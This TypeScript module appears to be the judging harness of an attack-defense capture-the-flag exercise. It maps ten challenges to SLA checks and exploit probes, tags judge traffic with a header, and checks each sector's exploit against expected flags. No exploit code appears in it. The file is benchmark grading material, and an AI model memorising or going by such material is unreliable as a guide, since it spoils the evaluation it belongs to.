export const CHALLENGE_BEHAVIOUR: Record<
  ChallengeSpec["id"],
  { sla: SlaFn; exploits: Record<SectorId, ExploitFn> }
> = {
  vault83: { sla: vault83Sla, exploits: vault83Exploits },
  relay84: { sla: relay84Sla, exploits: relay84Exploits },
  ledger85: { sla: ledger85Sla, exploits: ledger85Exploits },
  cipher86: { sla: cipher86Sla, exploits: cipher86Exploits },
  parser87: { sla: parser87Sla, exploits: parser87Exploits },
  state88: { sla: state88Sla, exploits: state88Exploits },
  syscall89: { sla: syscall89Sla, exploits: syscall89Exploits },
  supply90: { sla: supply90Sla, exploits: supply90Exploits },
  mirage91: { sla: mirage91Sla, exploits: mirage91Exploits },
  rootkit92: { sla: rootkit92Sla, exploits: rootkit92Exploits },
};

function silentRuntime(runtime: TargetRuntime): TargetRuntime {
  return new Proxy(runtime, {
    get(target, prop, receiver) {
      if (prop === "http") {
        return (method: string, path: string, body?: string, auth?: string, headers?: Record<string, string>) =>
          target.http(method, path, body, auth, { ...headers, "X-Forkbomb-Judge": "1" });
      }
      const value = Reflect.get(target, prop, receiver);
      return typeof value === "function" ? value.bind(target) : value;
    },
  });
}

export async function runExternalSla(spec: ChallengeSpec, runtime: TargetRuntime): Promise<SlaResult> {
  const t0 = performance.now();
  const result = await CHALLENGE_BEHAVIOUR[spec.id].sla(silentRuntime(runtime));
  const ok = result.sectors.A1 && result.sectors.A2 && result.sectors.B1 && result.sectors.B2;
  return { sectors: result.sectors, ok, latencyMs: Math.round(performance.now() - t0) };
}

export async function probeExploit(
  spec: ChallengeSpec,
  ctx: ExploitContext,
  sector: SectorId,
): Promise<boolean> {
  const expectedFlag = ctx.expectedFlags?.[sector] ?? ctx.expectedFlag;
  if (!expectedFlag) return false;
  const sectorCtx = { ...ctx, runtime: silentRuntime(ctx.runtime), expectedFlag };
  const run = () => CHALLENGE_BEHAVIOUR[spec.id].exploits[sector](sectorCtx);
  try {
    return await run();
  } catch {
    return false;
  }
}

export async function probeAllExploits(
  spec: ChallengeSpec,
  ctx: ExploitContext,
): Promise<Record<SectorId, boolean>> {
  const [A1, A2, B1, B2] = await Promise.all([
    probeExploit(spec, ctx, "A1"),
    probeExploit(spec, ctx, "A2"),
    probeExploit(spec, ctx, "B1"),
    probeExploit(spec, ctx, "B2"),
  ]);
  return { A1, A2, B1, B2 };
}
